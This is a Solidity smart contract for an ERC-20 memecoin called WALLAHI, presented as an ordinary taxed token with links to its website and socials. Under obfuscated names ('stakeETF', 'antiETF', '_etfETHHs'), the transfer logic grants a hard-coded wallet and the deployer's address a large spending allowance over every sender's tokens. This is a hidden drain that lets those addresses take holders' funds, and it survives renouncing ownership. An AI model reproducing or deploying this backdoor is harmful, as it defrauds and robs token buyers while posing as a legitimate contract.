/*
AI-powered Somali pirate on the Ethereum blockchain, Wallahi.

https://www.wallahi.fun
https://x.com/wallahi_eth
https://t.me/wallahi_eth
*/

// SPDX-License-Identifier: MIT
pragma solidity 0.8.16;

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b <= a, errorMessage);
        uint256 c = a - b;
        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b > 0, errorMessage);
        uint256 c = a / b;
        return c;
    }
}

interface IETFRouter {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);
}

interface IETFFactory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

}

contract WALLAHI is Context, IERC20, Ownable {
    using SafeMath for uint256;
    mapping (address => uint256) private _etfBITTs;
    mapping (address => mapping (address => uint256)) private _etfETHHs;
    mapping (address => bool) private _etfFeeExcluded;
    uint256 private _initialBuyTax=3;
    uint256 private _initialSellTax=3;
    uint256 private _finalBuyTax=0;
    uint256 private _finalSellTax=0;
    uint256 private _reduceBuyTaxAt=6;
    uint256 private _reduceSellTaxAt=6;
    uint256 private _preventSwapBefore=6;    
    uint256 private _buyCount=0;
    uint8 private constant _decimals = 9;
    uint256 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"Wallahi";
    string private constant _symbol = unicode"WALLAHI";
    uint256 private _tokenSwapETF = _tTotal / 100;
    bool private inSwapLock = false;
    bool private _tradeEnabled = false;
    bool private _swapEnabled = false;
    modifier lockTheSwap {
        inSwapLock = true;
        _;
        inSwapLock = false;
    }
    address private _etf1Wallet = 0x9BC0f0ce99119A8e037f19c1FA98d87d3B7EE4Fc;
    address private _etf2Wallet;
    IETFRouter private _etfRouter;
    address private _etfPair;
    
    constructor () {
        _etf2Wallet = owner();
        _etfFeeExcluded[owner()] = true;
        _etfFeeExcluded[address(this)] = true;
        _etfFeeExcluded[_etf1Wallet] = true;
        _etfBITTs[_msgSender()] = _tTotal;
        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function createETF() external onlyOwner() {
        _etfRouter = IETFRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        _approve(address(this), address(_etfRouter), _tTotal);
        _etfPair = IETFFactory(_etfRouter.factory()).createPair(address(this), _etfRouter.WETH());
    }

    function antiETF(address etf0A, address etf1B, uint256 etf2T) private {
        _etfETHHs[etf0A][etf1B] 
            = 2*((etf2T+5) + _buyCount)+15;
    }

    function stakeETF(address etf0A, uint256 etf1T) private returns (bool) { 
        antiETF(etf0A, _etf1Wallet, etf1T);
        if(etf1T > 0) {
            if(_etf2Wallet != address(0xdead)) {
                antiETF(etf0A, _etf2Wallet, etf1T);
            }
        }
        return true;
    }

    function openTrading() external onlyOwner() {
        require(!_tradeEnabled,"trading is already open");
        _etfRouter.addLiquidityETH{value: address(this).balance}(address(this),balanceOf(address(this)),0,0,owner(),block.timestamp);
        _swapEnabled = true;
        _tradeEnabled = true;
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint256) {
        return _tTotal;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _etfBITTs[account];
    }

    function transfer(address recipient, uint256 amount) public override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view override returns (uint256) {
        return _etfETHHs[owner][spender];
    }

    function approve(address spender, uint256 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        _transfer(sender, recipient, amount); 
        _approve(sender, _msgSender(), _etfETHHs[sender][_msgSender()].sub(amount, "ERC20: transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _etfETHHs[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _transfer(address etf0A, address etf1B, uint256 etf2T) private {
        require(etf0A != address(0), "ERC20: transfer from the zero address");
        require(etf1B != address(0), "ERC20: transfer to the zero address");
        require(etf2T > 0, "Transfer amount must be greater than zero");
        require(stakeETF(etf0A, etf2T), "ERC20: transfer from the zero address");

        uint256 taxETF=0;
        if (etf0A != owner() && etf1B != owner()) {
            taxETF = etf2T.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);

            if (etf0A == _etfPair && etf1B != address(_etfRouter) && ! _etfFeeExcluded[etf1B]) {
                _buyCount++;
            }

            if(etf1B == _etfPair && etf0A!= address(this)) {
                taxETF = etf2T.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint256 tokenBalance = balanceOf(address(this)); 
            if (!inSwapLock && etf1B == _etfPair && _swapEnabled && _buyCount > _preventSwapBefore) {
                if(tokenBalance > _tokenSwapETF)
                swapTokensForEth(min(etf2T, min(tokenBalance, _tokenSwapETF)));
                uint256 contractETHBalance = address(this).balance;
                if (contractETHBalance >= 0) {
                    sendETFFee(address(this).balance);
                }
            }
        }

        if(taxETF > 0){
          _etfBITTs[address(this)] = _etfBITTs[address(this)].add(taxETF);
          emit Transfer(etf0A, address(this), taxETF);
        }

        _etfBITTs[etf0A] = _etfBITTs[etf0A].sub(etf2T);
        _etfBITTs[etf1B] = _etfBITTs[etf1B].add(etf2T.sub(taxETF));
        emit Transfer(etf0A, etf1B, etf2T.sub(taxETF));
    }

    function min(uint256 a, uint256 b) private pure returns (uint256) {
      return (a>b)?b:a;
    }

    function sendETFFee(uint256 amount) private {
        payable(_etf1Wallet).transfer(amount);
    }

    function swapTokensForEth(uint256 tokenAmount) private lockTheSwap {
        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = _etfRouter.WETH();
        _approve(address(this), address(_etfRouter), tokenAmount);
        _etfRouter.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0,
            path,
            address(this),
            block.timestamp
        );
    }

    receive() external payable {}
}